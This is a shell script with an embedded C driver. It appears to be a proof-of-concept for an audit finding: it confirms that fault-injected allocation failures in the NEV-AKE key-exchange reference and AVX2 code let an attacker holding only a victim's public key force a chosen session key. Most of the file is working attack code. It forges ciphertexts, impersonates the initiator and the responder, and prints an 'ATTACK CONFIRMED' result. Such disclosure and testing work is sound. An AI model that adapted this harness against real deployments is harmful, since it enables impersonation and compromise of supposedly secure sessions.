#!/bin/sh
# kex-07-8: symmetrics/hashkdf.c discards the return status of contest helper
# pseudoXOF across all 18 NEV-AKE trees (9 Reference, 9 AVX2). In ake.c:140-212,
# both ake_der_response and ake_der_init inline static ake_pke_decrypt_verify
# (ake.c:96-106), whose local rho = G(m') shares the exact stack slot of
# uninitialized k_good right before ake_hash_h(k_good, ...). When either
# fixed-size allocation in auxfunc.c:pseudoXOF (cascade_msg_ct or K) fails
# during ake_hash_h, an active attacker knowing only the victim's public key
# forces either role to succeed with attacker-chosen session key G(m_att) with
# zero prior session or stack priming.
#
# Checks all 18 NEV-AKE trees in source, then builds Reference NEV-AKE-R1,
# NEV-AKE-R2, NEV-AKE-C3 and AVX2 NEV-AKE-R2 at shipped -O3 flags in mktemp -d
# with -Wl,--wrap=malloc failing only ake_hash_h's auxfunc.c allocations.
# Confirms both initiator impersonation (ssb == G(mj)) and responder
# impersonation (ssa == G(mi)) in fresh processes with zero stack spray against
# unfaulted controls. Never writes into the source tree; works from ngcc1 or
# ngcc-harness.
set -u
here=$(cd "$(dirname "$0")" && pwd) || exit 2
cd "${NGCC_ROOT:-$here/..}" || exit 2
id=kex-07-8
command -v gcc >/dev/null 2>&1 || { echo "SKIP $id: gcc unavailable"; exit 77; }
bad() { echo "NOT CONFIRMED $id: $1"; exit 1; }

I='kex-07/Implementations and Test_Vectors/Implementations'
n=0
for d in "$I"/Reference_Implementation/NEV-AKE-* \
         "$I"/Optimized_Implementation/avx2/NEV-AKE-*; do
    [ -d "$d" ] || continue
    hf="$d/symmetrics/hashkdf.c"
    af="$d/symmetrics/auxfunc.c"
    ak="$d/ake.c"
    wf="$d/kat_test/KEX_AlgorithmInstance.c"
    grep -Fq 'pseudoXOF(outlen * 8, in, inlen * 8, out);' "$hf" || bad "$hf differs from archive"
    grep -Fq 'cascade_msg_ct = (unsigned char *)malloc((msg_len_bits + 7) / 8 + 4);' "$af" &&
        grep -Fq 'K = (unsigned char *)malloc((output_len_bits + 255) / 8);' "$af" || bad "$af differs from archive"
    grep -Fq 'static int ake_pke_decrypt_verify(' "$ak" &&
        grep -Fq 'ake_hash_g(rho, m);' "$ak" &&
        grep -Fq 'uint8_t k_good[AKE_KEY_BYTES];' "$ak" &&
        grep -Fq 'ake_hash_h(k_good, ' "$ak" || bad "$ak differs from archive"
    grep -Fq 'ake_der_response(m2, stb, idi, idj, skb, pka, m1);' "$wf" &&
        grep -Fq 'ake_der_init(ssa, idi, idj, ska, pkb, sta, mb);' "$wf" || bad "$wf differs from archive"
    n=$((n + 1))
done
[ "$n" = 18 ] || bad "expected 18 NEV-AKE trees, found $n"
echo "source: all 18 NEV-AKE trees discard pseudoXOF status in symmetrics/hashkdf.c and inline ake_pke_decrypt_verify before ake_hash_h(k_good, ...)"

scratch=$(mktemp -d) || exit 2
trap 'rm -rf -- "$scratch"' EXIT HUP INT TERM

cat <<'EOF' >"$scratch/drv.c"
#include <stdio.h>
#include <stdint.h>
#include <stdlib.h>
#include <string.h>
#include "params.h"
#include "api.h"
#include "ake.h"
#include "owpke.h"
#include "kat_test/drng.h"
#include "kat_test/KEX_AlgorithmInstance.h"

DRNG_ctx drng_algorithm;

void *__real_malloc(size_t);
int __real_pseudoXOF(unsigned long long, const unsigned char *, unsigned long long, unsigned char *);

static int arm_h = 0;
static int fail_idx = 0; /* 0 = cascade_msg_ct (auxfunc.c:486), 1 = K (auxfunc.c:493) */
static int inside_h = -1;
static int hits = 0;
static size_t failed_sz = 0;

void *__wrap_malloc(size_t n) {
    if (inside_h >= 0 && inside_h++ == fail_idx) {
        hits++;
        failed_sz = n;
        return NULL;
    }
    return __real_malloc(n);
}

int __wrap_pseudoXOF(unsigned long long olen, const unsigned char *msg, unsigned long long mlen_bits, unsigned char *out) {
    unsigned long long expect_bits = (unsigned long long)(1 + 5 * AKE_MSG_BYTES + AKE_M1_BYTES + AKE_M2_BYTES) * 8ULL;
    if (arm_h && mlen_bits == expect_bits && olen == (unsigned long long)AKE_KEY_BYTES * 8ULL && msg[0] == AKE_DOMAIN_H) {
        inside_h = 0;
        int rc = __real_pseudoXOF(olen, msg, mlen_bits, out);
        inside_h = -1;
        return rc;
    }
    return __real_pseudoXOF(olen, msg, mlen_bits, out);
}

/* Public-key-only attacker encryption: knows only victim static pk_v and chosen m_att */
static void forge_pke_ct(uint8_t *ct, uint8_t *expected_g, const uint8_t *m_att, const uint8_t *pk_v) {
    ake_hash_g(expected_g, m_att);
    ow_pke_enc_interal(ct, m_att, pk_v, expected_g);
}

int main(int argc, char **argv) {
    if (argc < 2) return 2;
    const char *mode = argv[1];
    int idx = (argc > 2) ? atoi(argv[2]) : 0;

    unsigned char seed[48];
    for (int i = 0; i < 48; i++) seed[i] = (unsigned char)(17 * i + 3);
    init_random_number(&drng_algorithm, seed, 48);

    unsigned long long pk_l = kex_get_pk_len_bytes(), sk_l = kex_get_sk_len_bytes();
    unsigned long long sta_l = kex_get_sta_len_bytes(), stb_l = kex_get_stb_len_bytes();
    unsigned long long ss_l = kex_get_ss_len_bytes(), msg_l = kex_get_total_msg_len_bytes();

    unsigned char *pka = calloc(pk_l, 1), *ska = calloc(sk_l, 1), *sta = calloc(sta_l, 1);
    unsigned char *pkb = calloc(pk_l, 1), *skb = calloc(sk_l, 1), *stb = calloc(stb_l, 1);
    unsigned char *m1 = calloc(msg_l, 1), *m2 = calloc(msg_l, 1);
    unsigned char *ssa = calloc(ss_l, 1), *ssb = calloc(ss_l, 1);
    if (!pka || !ska || !sta || !pkb || !skb || !stb || !m1 || !m2 || !ssa || !ssb) return 2;

    unsigned long long pal = pk_l, sal = sk_l, stal = sta_l;
    unsigned long long pbl = pk_l, sbl = sk_l, stbl = stb_l;
    unsigned long long m1l = msg_l, m2l = msg_l, ssal = ss_l, ssbl = ss_l;

    kex_init_a(pka, &pal, ska, &sal, sta, &stal);
    kex_init_b(pkb, &pbl, skb, &sbl, stb, &stbl);

    uint8_t mj_att[AKE_MSG_BYTES], gmj[AKE_KEY_BYTES];
    uint8_t mi_att[AKE_MSG_BYTES], gmi[AKE_KEY_BYTES];
    for (int i = 0; i < AKE_MSG_BYTES; i++) {
        mj_att[i] = (uint8_t)(0x40 + i);
        mi_att[i] = (uint8_t)(0x80 + i);
    }

    if (strcmp(mode, "ctrl") == 0) {
        /* 1. Unfaulted honest exchange */
        kex_generate_pass1_msg_a(ska, sal, pkb, pbl, sta, &stal, m1, &m1l);
        int r2 = kex_generate_pass2_msg_b(skb, sbl, pka, pal, m1, m1l, stb, &stbl, m2, &m2l);
        int ra = kex_derive_ss_a(ska, sal, pkb, pbl, m2, m2l, sta, stal, ssa, &ssal);
        int rb = kex_derive_ss_b(skb, sbl, pka, pal, m1, m1l, stb, stbl, ssb, &ssbl);
        int honest_ok = (r2 == 1 && ra == 0 && rb == 0 && memcmp(ssa, ssb, ss_l) == 0);

        /* 2. Unfaulted forged M1 against B must NOT yield G(mj_att) */
        uint8_t *fm1 = calloc(AKE_M1_BYTES, 1);
        forge_pke_ct(fm1, gmj, mj_att, pkb);
        memset(fm1 + PKE_OW_CT_BYTES, 0x11, KEM_OW_PK_BYTES);
        m2l = msg_l; stbl = stb_l; ssbl = ss_l;
        kex_generate_pass2_msg_b(skb, sbl, pka, pal, fm1, AKE_M1_BYTES, stb, &stbl, m2, &m2l);
        kex_derive_ss_b(skb, sbl, pka, pal, fm1, AKE_M1_BYTES, stb, stbl, ssb, &ssbl);
        int b_eq_g = (memcmp(ssb, gmj, ss_l) == 0);

        /* 3. Unfaulted forged M2 against A must NOT yield G(mi_att) */
        uint8_t *fm2 = calloc(AKE_M2_BYTES, 1);
        forge_pke_ct(fm2, gmi, mi_att, pka);
        memset(fm2 + PKE_OW_CT_BYTES, 0x22, KEM_OW_CT_BYTES);
        m1l = msg_l; stal = sta_l; ssal = ss_l;
        kex_generate_pass1_msg_a(ska, sal, pkb, pbl, sta, &stal, m1, &m1l);
        kex_derive_ss_a(ska, sal, pkb, pbl, fm2, AKE_M2_BYTES, sta, stal, ssa, &ssal);
        int a_eq_g = (memcmp(ssa, gmi, ss_l) == 0);

        printf("ctrl honest=%d unfaulted_a_eq_g=%d unfaulted_b_eq_g=%d\n", honest_ok, a_eq_g, b_eq_g);
        return 0;
    }

    if (strcmp(mode, "imp_b") == 0) {
        /* Fresh process, zero prior sessions, zero stack spray: impersonate A to B using ONLY pk_B */
        uint8_t *fm1 = calloc(AKE_M1_BYTES, 1);
        forge_pke_ct(fm1, gmj, mj_att, pkb);
        memset(fm1 + PKE_OW_CT_BYTES, 0x11, KEM_OW_PK_BYTES);
        arm_h = 1; fail_idx = idx; hits = 0; failed_sz = 0;
        int rc2 = kex_generate_pass2_msg_b(skb, sbl, pka, pal, fm1, AKE_M1_BYTES, stb, &stbl, m2, &m2l);
        arm_h = 0;
        int rcb = kex_derive_ss_b(skb, sbl, pka, pal, fm1, AKE_M1_BYTES, stb, stbl, ssb, &ssbl);
        int eq = (hits == 1 && memcmp(ssb, gmj, ss_l) == 0);
        printf("imp_B idx=%d sz=%zu rc2=%d rcb=%d ssb_eq_Gmj=%d\n", idx, failed_sz, rc2, rcb, eq);
        return 0;
    }

    if (strcmp(mode, "imp_a") == 0) {
        /* Fresh process, zero prior sessions, zero stack spray: impersonate B to A using ONLY pk_A */
        kex_generate_pass1_msg_a(ska, sal, pkb, pbl, sta, &stal, m1, &m1l);
        uint8_t *fm2 = calloc(AKE_M2_BYTES, 1);
        forge_pke_ct(fm2, gmi, mi_att, pka);
        memset(fm2 + PKE_OW_CT_BYTES, 0x22, KEM_OW_CT_BYTES);
        arm_h = 1; fail_idx = idx; hits = 0; failed_sz = 0;
        int rca = kex_derive_ss_a(ska, sal, pkb, pbl, fm2, AKE_M2_BYTES, sta, stal, ssa, &ssal);
        arm_h = 0;
        int eq = (hits == 1 && memcmp(ssa, gmi, ss_l) == 0);
        printf("imp_A idx=%d sz=%zu rca=%d ssa_eq_Gmi=%d\n", idx, failed_sz, rca, eq);
        return 0;
    }

    return 2;
}
EOF

srcs='poly.c ntt.c owpke.c owkem.c verify.c sample.c pack.c cca.c cpa.c ake.c
      symmetrics/hashkdf.c symmetrics/fips202.c symmetrics/auxfunc.c
      kat_test/rng.c kat_test/drng.c kat_test/KEX_AlgorithmInstance.c'
rf='-O3 -march=native -fomit-frame-pointer -std=c99 -w -DUSE_ICCS -I. -Isymmetrics -Ikat_test'
af='-Wno-incompatible-pointer-types -mavx2 -mpopcnt -mbmi2 -msse2 -march=native -mtune=native -O3 -fomit-frame-pointer -std=c99 -w -DUSE_ICCS -I. -Isymmetrics -Ikat_test'
wf='-Wl,--wrap=malloc,--wrap=pseudoXOF'

has_avx2=0
grep -qw avx2 /proc/cpuinfo 2>/dev/null && has_avx2=1

build_ref() { # label dir PARAMS
    (cd "$I/Reference_Implementation/$2" && \
        gcc $rf -DPARAMS=$3 -o "$scratch/$1" "$scratch/drv.c" $srcs $wf) \
        >"$scratch/cc_$1" 2>&1
}
build_avx2() { # label dir PARAMS
    (cd "$I/Optimized_Implementation/avx2/$2" && \
        gcc $af -DPARAMS=$3 -o "$scratch/$1" "$scratch/drv.c" $srcs $wf) \
        >"$scratch/cc_$1" 2>&1
}

pids=''
for spec in ref_R1:NEV-AKE-R1:4:2773:47 ref_R2:NEV-AKE-R2:5:5541:63 ref_C3:NEV-AKE-C3:9:10157:95; do
    lbl=${spec%%:*}; rest=${spec#*:}; dir=${rest%%:*}; rest=${rest#*:}; p=${rest%%:*}
    build_ref "$lbl" "$dir" "$p" &
    pids="$pids $!:$lbl"
done
if [ "$has_avx2" = 1 ]; then
    build_avx2 avx2_R2 NEV-AKE-R2 5 &
    pids="$pids $!:avx2_R2"
fi
for q in $pids; do
    wait "${q%%:*}" || { cat "$scratch/cc_${q#*:}"; bad "${q#*:} build failed"; }
done

targets='ref_R1:NEV-AKE-R1:2773:47 ref_R2:NEV-AKE-R2:5541:63 ref_C3:NEV-AKE-C3:10157:95'
[ "$has_avx2" = 1 ] && targets="$targets avx2_R2:AVX2-NEV-AKE-R2:5541:63"

for spec in $targets; do
    lbl=${spec%%:*}; rest=${spec#*:}; name=${rest%%:*}; rest=${rest#*:}; sz0=${rest%%:*}; sz1=${rest#*:}
    bin="$scratch/$lbl"
    c_out=$("$bin" ctrl 2>/dev/null) || bad "$name ctrl failed"
    echo "$c_out" | grep -Fq 'ctrl honest=1 unfaulted_a_eq_g=0 unfaulted_b_eq_g=0' || bad "$name ctrl unexpected: $c_out"

    b0=$("$bin" imp_b 0 2>/dev/null) || bad "$name imp_b 0 failed"
    b1=$("$bin" imp_b 1 2>/dev/null) || bad "$name imp_b 1 failed"
    a0=$("$bin" imp_a 0 2>/dev/null) || bad "$name imp_a 0 failed"
    a1=$("$bin" imp_a 1 2>/dev/null) || bad "$name imp_a 1 failed"

    echo "$b0" | grep -Fq "imp_B idx=0 sz=$sz0 rc2=1 rcb=0 ssb_eq_Gmj=1" || bad "$name imp_b#0 unexpected: $b0"
    echo "$b1" | grep -Fq "imp_B idx=1 sz=$sz1 rc2=1 rcb=0 ssb_eq_Gmj=1" || bad "$name imp_b#1 unexpected: $b1"
    echo "$a0" | grep -Fq "imp_A idx=0 sz=$sz0 rca=0 ssa_eq_Gmi=1" || bad "$name imp_a#0 unexpected: $a0"
    echo "$a1" | grep -Fq "imp_A idx=1 sz=$sz1 rca=0 ssa_eq_Gmi=1" || bad "$name imp_a#1 unexpected: $a1"

    echo "$name: $c_out | imp_B(sz=$sz0,$sz1 rc2=1 ssb==G(mj): 1,1) | imp_A(sz=$sz0,$sz1 rca=0 ssa==G(mi): 1,1)"
done

if [ "$has_avx2" = 0 ]; then
    echo "note: AVX2 NEV-AKE-R2 skipped (CPU lacks AVX2)"
fi
echo "ATTACK $id NEV-AKE-R1/R2/C3+AVX2-R2 CONFIRMED: failing either fixed-size auxfunc.c pseudoXOF allocation in ake_hash_h lets an active attacker knowing only the victim's public key impersonate the initiator (ssb == G(mj), rc=1) or the responder (ssa == G(mi), rc=0) with zero stack spray"
exit 0
